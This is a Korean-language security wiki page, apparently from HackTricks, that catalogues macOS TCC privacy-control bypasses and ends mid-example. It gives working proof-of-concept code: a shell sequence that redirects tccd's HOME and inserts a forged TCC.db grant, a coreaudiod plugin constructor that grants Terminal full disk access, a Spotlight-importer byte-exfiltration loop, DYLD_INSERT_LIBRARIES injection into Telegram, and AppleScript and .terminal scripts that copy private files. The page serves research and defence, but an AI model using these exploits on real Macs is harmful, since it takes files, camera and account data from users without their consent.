# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>macOS TCC 우회

{{#include ../../../../../banners/hacktricks-training.md}}

TCC 권한 저장 및 Automation 발신자/대상 귀속에 대해서는 [macOS TCC 개요](../index.html#identify-apple-events-sender-and-target-grants)를 참조하세요.

## <span class="translation-source-anchor" id="by-functionality"></span>기능별

### <span class="translation-source-anchor" id="write-bypass"></span>쓰기 우회

이것은 우회가 아니라 TCC가 작동하는 방식일 뿐입니다. **쓰기 작업은 보호하지 않습니다**. Terminal에 사용자의 데스크탑을 읽을 권한이 **없더라도 해당 위치에 파일을 쓸 수 있습니다**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

새 **파일**에 **확장 속성 `com.apple.macl`** 이 추가되어 **파일을 만든 앱**에 읽기 권한을 부여합니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>TCC 클릭재킹

사용자가 알아차리지 못한 채 **승인**하도록 TCC 메시지 위에 **창을 겹쳐 띄울 수 있습니다** . PoC는 [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking)에서 확인할 수 있습니다.<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>임의 이름으로 TCC 요청

공격자는 **`Info.plist`** 에서 **원하는 이름의 앱을 만들고** (예: Finder, Google Chrome...) TCC로 보호되는 위치에 대한 접근을 요청하게 할 수 있습니다. 사용자는 정식 앱이 접근을 요청한다고 생각하게 됩니다.\
또한 **Dock에서 정식 앱을 제거하고 가짜 앱을 대신 넣을 수도 있습니다**. 따라서 사용자가 가짜 앱(같은 아이콘을 사용할 수 있음)을 클릭하면 정식 앱을 실행하고 TCC 권한을 요청한 뒤 악성 코드를 실행할 수 있으며, 사용자는 정식 앱이 접근을 요청했다고 믿게 됩니다.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

자세한 정보와 PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>SSH 우회

기본적으로 **SSH를 통한 접근에는 “전체 디스크 접근 권한”이 있었습니다**. 이를 비활성화하려면 목록에 표시된 상태로 비활성화해야 합니다(목록에서 제거해도 해당 권한은 없어지지 않습니다):<sup>[[2]](#references)</sup>

![임의 이름으로 TCC 요청 - SSH 우회: 기본적으로 SSH를 통한 접근에는 “전체 디스크 접근 권한”이 있었습니다. 이를 비활성화하려면 목록에 표시된 상태로 비활성화해야 합니다(목록에서 제거해도...](<../../../../../images/image (1077).png>)

일부 **악성 코드가 이 보호 기능을 우회한 사례**는 다음과 같습니다:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> 이제 SSH를 활성화하려면 **전체 디스크 접근 권한**이 필요합니다.

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>확장자 처리 - CVE-2022-26767

**`com.apple.macl`** 속성은 **특정 앱에 파일 읽기 권한을 부여하기 위해** 파일에 추가됩니다. 이 속성은 파일을 앱 위로 **드래그\&앤 드롭**할 때 설정되거나, 사용자가 파일을 **두 번 클릭**해 **기본 앱**으로 열 때 설정됩니다.

따라서 사용자는 **악성 앱을 등록해** 모든 확장자를 처리하게 한 다음 Launch Services를 호출하여 파일을 **열** 수 있습니다(그러면 악성 앱에 해당 파일을 읽을 권한이 부여됩니다).<sup>[[23]](#references)</sup>

### iCloud

이 권한이 있으면 **`com.apple.private.icloud-account-access`** 를 통해 **`com.apple.iCloudHelper`** XPC 서비스와 통신하여 **iCloud 토큰을 제공받을** 수 있습니다.

**iMovie**와 **Garageband**에는 이 권한과 이를 허용하는 다른 권한들이 있었습니다.

이 권한을 이용해 **iCloud 토큰을 얻는** 익스플로잇에 대한 자세한 **정보**는 다음 발표를 확인하세요: [**#OBTS v5.0: "What Happens on your Mac, Stays on Apple's iCloud?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Darwin 알림 이름을 통한 Spotlight 임포터 정보 유출

Spotlight 임포터는 Spotlight가 `GetMetadataForFile` 콜백에 전달하는 파일을 읽을 수 있습니다. 전체 디스크 접근 권한이 없는 일반 프로세스는 읽을 수 없는 경우에도 마찬가지입니다. [TCC 인증 프로세스에 코드를 삽입하는 것](../macos-tcc-credential-and-data-theft.md)과 달리, 이 방법을 사용하려면 임포터를 설치할 수 있고 이에 맞는 Spotlight 인덱싱 이벤트를 유발할 수 있는 로컬 접근 권한이 필요합니다. 임포터는 샌드박스에 격리되어 있지만, 이름만 사용하는 Darwin 알림으로 샌드박스 밖의 리스너에 바이트를 전달할 수 있습니다. 이는 데이터 유출 채널이지, 임포터에서 루트 권한을 얻거나 임의의 파일에 접근하는 방법은 아닙니다.<sup>[[24]](#references)</sup>

임포터의 `Info.plist`에서 `CFBundleDocumentTypes` → `LSItemContentTypes` 아래에 대상 파일 유형을 선언한 다음, 번들을 `~/Library/Spotlight/` 또는 앱의 `Contents/Library/Spotlight/`에 설치합니다. `mdimport -L`로 등록 여부를 확인합니다. 번들 배치와 파일 유형 일치에 관한 내용은 [Spotlight 임포터 섹션](../../../../macos-auto-start-locations.md#spotlight-plugins)을 참조하세요. 임포터는 Spotlight가 해당 임포터를 선택한 파일만 받습니다. 일반적으로 기존 임포터가 우선 적용됩니다. macOS 26 Tahoe에서 보고된 테스트에 따르면 `mdimport -i`는 즉시 재귀 인덱싱을 안정적으로 강제하지 않았지만, `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter`는 해당 임포터가 처리 대상으로 선언한 UTI의 재가져오기를 요청했습니다.<sup>[[24]](#references)</sup>

채널을 테스트하려면 `notifyutil -w TEST_TEST_TEST`로 샌드박스 밖에서 리스너를 시작한 다음, `CFNotificationCenterGetDarwinNotifyCenter()`와 `NULL` 객체 및 `userInfo`를 사용해 알림을 게시합니다. `userInfo` 페이로드가 있는 분산 알림과 달리 Darwin 알림에는 이름만 있습니다. 바이너리 데이터의 경우 `notify_register_dispatch`를 사용해 외부 리스너가 10진수 이름 `0`부터 `255`까지 수신하도록 등록하고, 각 콜백의 등록 항목을 바이트 값에 대응시킵니다. `GetMetadataForFile` 내에서 Spotlight가 제공한 `pathToFile`만 읽고, 각 바이트를 10진수 알림 이름으로 전송합니다:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

리스너는 TCC로 보호된 파일 자체를 읽는 대신 바이트 시퀀스를 재구성합니다. 공개된 PoC는 macOS 26에서 SIP가 활성화된 상태로, FDA 권한이 없는 터미널에서 `knowledgeC.db`의 처음 64바이트를 복구했습니다. 대역폭이 낮아 대량 복사에 신뢰할 수 있는 방법은 아닙니다. Spotlight가 대상 파일을 인덱싱하거나 재인덱싱하지 않을 수 있고, 임포터 인스턴스가 동시에 실행되면 알림 스트림이 뒤섞일 수 있습니다. 다른 샌드박스 경계 우회 기법은 [macOS Sandbox Debug & Bypass](../../macos-sandbox/macos-sandbox-debug-and-bypass/)를 참조하세요.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / 자동화

**`kTCCServiceAppleEvents`** 권한이 있는 앱은 다른 **앱을 제어**할 수 있습니다. 즉, 다른 앱에 부여된 **권한을 악용**할 수 있습니다.<sup>[[2]](#references)</sup>

AppleScript에 관한 자세한 정보는 다음을 확인하세요:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

예를 들어 앱에 **`iTerm`** 에 대한 자동화 권한이 있다면, 이 예시에서는 **`Terminal`** 이 iTerm에 접근할 수 있습니다:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>iTerm에 대한 접근

FDA 권한이 없는 Terminal은 해당 권한이 있는 iTerm을 호출해 이를 사용하여 작업을 수행할 수 있습니다:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Finder에 대한 접근

또는 앱에 Finder 접근 권한이 있다면 다음과 같은 스크립트를 실행할 수 있습니다:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>앱 동작 방식

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

사용자 영역의 **tccd 데몬**은 **`HOME`** **env** 변수를 사용해 다음 경로의 TCC 사용자 데이터베이스에 접근합니다: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

[이 Stack Exchange 게시물](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)에 따르면, 그리고 TCC 데몬이 현재 사용자의 도메인 내에서 `launchd`를 통해 실행되므로, 데몬에 전달되는 **모든 환경 변수를 제어할 수 있습니다** .<sup>[[19]](#references)</sup>\
따라서 **공격자는 `$HOME` 환경** 변수를 **`launchctl`** 에서 설정해 **제어 가능한** **디렉터리**를 가리키게 한 다음, **재시작하고** **TCC** 데몬을 그런 다음 **TCC 데이터베이스를 직접 수정해** 최종 사용자에게 확인을 요청하지 않고도 스스로 **사용 가능한 모든 TCC 권한**을 부여할 수 있습니다.<sup>[[1]](#references)</sup>\
개념 증명:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - 참고 사항

Notes는 TCC로 보호되는 위치에 접근할 수 있었지만 새로 생성한 메모는 **보호되지 않는 위치에 저장**되었습니다. 따라서 공격자는 Notes에 보호된 파일을 메모로 복사하도록 한 뒤, 보호되지 않는 위치에 저장된 복사본의 데이터에 접근할 수 있었습니다:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - 전이

라이브러리 `libsecurity_translocate`를 사용하는 바이너리 `/usr/libexec/lsd`에는 `com.apple.private.nullfs_allow` 권한이 있어 **nullfs** 마운트를 생성할 수 있었고, `com.apple.private.tcc.allow` 권한도 있었습니다. 모든 파일에 접근할 수 있도록 **`kTCCServiceSystemPolicyAllFiles`** 권한도 있었습니다.

"Library"에 격리 속성을 추가하고 **`com.apple.security.translocation`** XPC 서비스를 호출하면, Library가 **`$TMPDIR/AppTranslocation/d/d/Library`** 에 매핑되어 Library 안의 모든 문서에 **접근할** 수 있었습니다.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - FileProvider 심볼릭 링크 경쟁 조건

파일 작업을 **권한이 높은 헬퍼** (여기서는 **`fileproviderd`** / `Files.app`)에 위임하는 앱은 **사용자를 대신해** 항목을 복사하거나 이동합니다. 따라서 복사 작업은 호출자가 아니라 헬퍼의 권한으로 실행됩니다.

Jamf Threat Labs는 작업 전에 수행되는 심볼릭 링크 검증에 **경쟁 조건을 유발할 수 있음**을 밝혔습니다. 검사 대상인 **마지막** 경로 구성 요소에 심볼릭 링크를 심는 대신, 공격자는 복사가 이미 시작된 **후에** 경로의 **중간** 디렉터리를 바꿉니다. 그러면 권한이 높은 헬퍼가 공격자가 제어하는 링크를 따라가 TCC로 보호된 위치를 **확인 요청을 표시하지 않고** 읽거나 씁니다.<sup>[[5]](#references)</sup>

경로에 무작위 UUID가 포함되어 **있지 않은** 디렉터리(예: `~/Library/Mobile Documents/com~apple~CloudDocs`)는 공격자가 경쟁 조건을 유발할 전체 경로를 예측할 수 있으므로 가장 쉬운 표적입니다.

> [!TIP]
> 찾아야 할 일반적인 패턴은 다음과 같습니다. **경로를 두 번 이상 확인하는 권한 있는 프로세스** (확인 후 사용하거나, `rename()`/`copyfile()`에서 소스와 대상을 각각 확인하는 경우)는 경로 중간의 디렉터리를 바꿔치기해 경쟁 상태를 일으킬 수 있습니다. 실제로 이 취약한 시간대를 차단하는 방법은 `O_NOFOLLOW_ANY`, 이미 열린 디렉터리 FD에서 `openat()`을 사용하는 것, 또는 `realpath()`를 사용한 뒤 다시 검증하는 것뿐입니다.

자세한 내용은 [**Jamf Threat Labs의 분석 글**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)을 참조하세요.<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3`는 환경 변수로 제어되는 로깅 훅을 추가하는 `SQLITE_ENABLE_SQLLOG`을 활성화해 빌드할 수 있습니다([업스트림 `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)).<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – **열리는 모든 데이터베이스**에 대해 **데이터베이스 파일의 복사본**과 SQL 문 로그를 `path`에 씁니다(해당 디렉터리는 미리 존재해야 합니다).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – DB를 열거나 연결할 때 기존 복사본을 재사용하지 않고 **매번 새 복사본을 만듭니다** .
- **`SQLITE_SQLLOG_CONDITIONAL`** – 기본 DB 옆에 `<database>-sqllog` 파일이 있는 경우에만 연결을 기록합니다.

이 변수를 **FDA** 권한이 있고 SQLite 데이터베이스를 여는 프로세스에 주입할 수 있다면, 해당 프로세스는 **보호된 데이터베이스를 복사해** 여러분이 제어하는 디렉터리에 저장합니다. 대상 파일 이름은 공격자가 제어하는 데이터에서 파생되므로, **대상 경로에 심어 둔 심볼릭 링크**를 이용하면 같은 원시 기능으로 대상 프로세스의 권한을 사용한 **임의 파일 쓰기**가 가능합니다.

### **SQLITE_AUTO_TRACE**

환경 변수 **`SQLITE_AUTO_TRACE`** 를 설정하면 **`libsqlite3.dylib`** 라이브러리가 모든 SQL 쿼리를 **기록**하기 시작합니다. 많은 애플리케이션이 이 라이브러리를 사용했기 때문에, 이들 애플리케이션의 SQLite 쿼리를 모두 기록할 수 있었습니다.<sup>[[22]](#references)</sup>

여러 Apple 애플리케이션이 이 라이브러리를 사용해 TCC로 보호되는 정보에 접근했습니다.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>환경 변수로 유도되는 파일 쓰기 찾기

앞의 두 사례는 같은 일반적인 기법의 예이므로, 더 찾아볼 가치가 있습니다. **TCC 권한이 있는 앱에 로드되는 프레임워크는 디버그/로깅 환경 변수를 노출하는 경우가 많으며, 이 변수를 이용하면 프로세스가 호출자가 지정한 경로에 파일을 만들 수 있습니다**.

찾는 절차:

1. FDA 또는 다른 유용한 TCC 권한이 있는 대상(`Music`, `TV`, `Terminal`, MDM 에이전트 등)을 고르고, 연결된 프레임워크를 나열합니다(`otool -L`, `vmmap`).
2. 해당 프레임워크에서 `getenv` 문자열을 검색합니다: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. `launchctl setenv NAME /path/you/control`을 사용해 후보 변수를 설정하고, 앱을 실행한 뒤 `fs_usage -w -f filesys <pid>` 또는 `sudo fs_usage | grep <path>`로 파일 시스템에서 어떤 동작을 하는지 살펴봅니다.
4. 프로세스가 내 디렉터리에 파일을 **생성하거나 이름을 바꾼다면** , 파일 쓰기 원시 기능을 확보한 것입니다. 대상 경로를 심볼릭 링크로 지정하거나(또는 위의 CVE-2024-44131처럼 중간 디렉터리에서 경쟁 상태를 일으켜) `~/Library/Application Support/com.apple.TCC/TCC.db`로 경로를 바꿔 쓰도록 할 수 있습니다.

> [!TIP]
> 이 방법에는 두 가지 제약이 있습니다. 첫째, 앱에 다음 권한이 없으면 **`DYLD_*` 변수는 강화된 런타임 바이너리에서 무시됩니다** [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) 권한(“앱이 동적 링커 환경 변수의 영향을 받을 수 있는지를 나타내는 불리언 값으로, 이 변수를 사용해 앱 프로세스에 코드를 주입할 수 있습니다”)이 해당 권한을 앱에 포함해야 합니다. 자세한 내용은 [공증: 강화된 런타임](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)을 참조하세요. 둘째, Apple은 보고된 프레임워크 디버그 변수를 하나씩 제거하므로, 한 macOS 릴리스에서 작동한 변수가 다음 릴리스에서는 사라지는 경우가 많습니다. 하나를 설정한 뒤 앱이 아무런 메시지 없이 실행을 거부하면 해당 변수가 이미 필터링된 것으로 간주하세요.<sup>[[7]](#references)[[8]](#references)</sup>

링커 변수로 동일한 기법을 사용하는 방법은 [macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md)를 참조하세요.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Apple 원격 데스크톱

루트 권한으로 이 서비스를 활성화하면 **ARD 에이전트가 전체 디스크 접근 권한을 갖게 되며** , 사용자가 이를 악용해 새로운 **TCC 사용자 데이터베이스**를 복사하도록 할 수 있습니다.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>**NFSHomeDirectory**를 통한 방법

TCC는 사용자의 HOME 폴더에 데이터베이스를 두고 **$HOME/Library/Application Support/com.apple.TCC/TCC.db**에서 사용자별 리소스 접근을 제어합니다.\
따라서 사용자가 $HOME 환경 변수가 **다른 폴더**를 가리키도록 설정한 뒤 TCC를 재시작할 수 있다면, **/Library/Application Support/com.apple.TCC/TCC.db**에 새 TCC 데이터베이스를 만들고 TCC가 어떤 앱에든 원하는 TCC 권한을 부여하도록 속일 수 있습니다.

> [!TIP]
> Apple은 사용자의 프로필에 저장된 **`NFSHomeDirectory`** 속성의 설정을 **`$HOME` 값**으로 사용한다는 점에 유의하세요. 따라서 이 값을 수정할 권한이 있는 앱(**`kTCCServiceSystemPolicySysAdminFiles`**)을 침해하면, TCC 우회와 함께 이 옵션을 **무기화**할 수 있습니다.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - 디렉터리 유틸리티](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

**첫 번째 POC**에서는 [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/)와 [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/)를 사용해 사용자의 **HOME** 폴더를 수정합니다.

1. 대상 앱의 _csreq_ 블롭을 가져옵니다.
2. 필요한 접근 권한과 _csreq_ 블롭이 포함된 가짜 _TCC.db_ 파일을 심습니다.
3. [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/)로 사용자의 Directory Services 항목을 내보냅니다.
4. Directory Services 항목을 수정해 사용자의 홈 디렉터리를 변경합니다.
5. 수정한 Directory Services 항목을 [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/)로 가져옵니다.
6. 사용자의 _tccd_ 를 중지한 뒤 프로세스를 재부팅합니다.

두 번째 POC에서는 **`/usr/libexec/configd`** 를 사용했으며, 이 프로세스에는 값이 `kTCCServiceSystemPolicySysAdminFiles`인 `com.apple.private.tcc.allow`가 있었습니다.\
**`configd`** 를 **`-t`** 옵션과 함께 실행할 수 있었으며, 공격자는 **불러올 사용자 지정 번들**을 지정할 수 있었습니다. 따라서 이 익스플로잇은 사용자의 **`dsexport`** 및 **`dsimport`** 방식을 **대체해** **`configd` 코드 주입**을 사용합니다.

자세한 내용은 [**원본 보고서**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)를 확인하세요.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>프로세스 인젝션을 통한 방법

프로세스 내부에 코드를 삽입하고 해당 프로세스의 TCC 권한을 악용하는 기법은 여러 가지가 있습니다.


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

또한 TCC를 우회하는 데 가장 흔히 사용되는 프로세스 인젝션 방식은 **플러그인(라이브러리 로드)** 을 이용하는 것입니다.\
플러그인은 일반적으로 라이브러리나 plist 형태의 추가 코드로, **주 애플리케이션이 로드**하며 해당 애플리케이션의 컨텍스트에서 실행됩니다. 따라서 주 애플리케이션이 TCC 제한 파일에 접근할 수 있다면(권한이 부여되었거나 엔타이틀먼트가 있는 경우), **사용자 지정 코드도 해당 파일에 접근할 수 있습니다**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - 디렉토리 유틸리티

애플리케이션 `/System/Library/CoreServices/Applications/Directory Utility.app`에는 **`kTCCServiceSystemPolicySysAdminFiles`** 엔타이틀먼트가 있었고, **`.daplug`** 확장자를 가진 플러그인을 로드했으며, **강화된 런타임이 적용되어 있지 않았습니다** .

이 CVE를 악용하기 위해 **`NFSHomeDirectory`** 를 **변경하여** (앞서 언급한 엔타이틀먼트를 악용) **사용자의 TCC 데이터베이스를 장악**하고 TCC를 우회합니다.

자세한 내용은 [**원본 보고서**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)를 확인하세요.<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

바이너리 **`/usr/sbin/coreaudiod`** 에는 `com.apple.security.cs.disable-library-validation` 및 `com.apple.private.tcc.manager` 엔타이틀먼트가 있었습니다. 첫 번째 엔타이틀먼트는 **코드 인젝션을 허용**했고, 두 번째 엔타이틀먼트는 **TCC 관리 권한**을 부여했습니다.

이 바이너리는 `/Library/Audio/Plug-Ins/HAL` 폴더에서 **타사 플러그인**을 로드할 수 있었습니다. 따라서 다음 PoC를 사용하면 **플러그인을 로드하고 TCC 권한을 악용**할 수 있었습니다.<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

자세한 내용은 [**원본 보고서**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)를 확인하세요.<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>장치 추상화 계층(DAL) 플러그인

Core Media I/O를 통해 카메라 스트림을 여는 시스템 애플리케이션(TCC 권한 **`kTCCServiceCamera`** 이 있는 앱)은 SIP 제한이 적용되지 않는 `/Library/CoreMediaIO/Plug-Ins/DAL`에 있는 플러그인을 **프로세스 내에서 로드**합니다.

해당 위치에 일반적인 **생성자**가 포함된 라이브러리를 저장하는 것만으로도 **코드를 삽입**할 수 있습니다.

여러 Apple 애플리케이션이 이 취약점의 영향을 받았습니다.

### Firefox

Firefox 애플리케이션에는 `com.apple.security.cs.disable-library-validation` 및 `com.apple.security.cs.allow-dyld-environment-variables` 엔타이틀먼트가 있었습니다.<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

이를 쉽게 악용하는 방법은 [**원본 보고서에서 확인하세요**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

바이너리 `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl`에는 **`com.apple.private.tcc.allow`** 및 **`com.apple.security.get-task-allow`** 엔타이틀먼트가 있어, 프로세스 내부에 코드를 삽입하고 TCC 권한을 사용할 수 있었습니다.

### <span class="translation-source-anchor" id="cve-2023-26818---telegram"></span>CVE-2023-26818 - 텔레그램

Telegram에는 **`com.apple.security.cs.allow-dyld-environment-variables`** 및 **`com.apple.security.cs.disable-library-validation`** 권한이 있었기 때문에 이를 악용해 카메라로 녹화하는 등의 **권한에 접근**할 수 있었습니다. 페이로드는 [**기술 보고서에서 확인할 수 있습니다**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

환경 변수를 사용해 라이브러리를 로드하는 방법에 주목하세요. 이 라이브러리를 주입하기 위해 **사용자 지정 plist**를 만들고, **`launchctl`** 을 사용해 실행했습니다:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>open 호출을 통해

샌드박스 상태에서도 **`open`** 을 호출할 수 있습니다.

### <span class="translation-source-anchor" id="terminal-scripts"></span>터미널 스크립트

기술 분야 종사자가 사용하는 컴퓨터에서는 적어도 터미널에 **전체 디스크 접근 권한(FDA)** 을 부여하는 일이 꽤 흔합니다. 이 권한을 사용해 **`.terminal`** 스크립트를 호출할 수도 있습니다.

**`.terminal`** 스크립트는 다음과 같은 plist 파일이며, 실행할 명령은 **`CommandString`** 키에 지정합니다:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
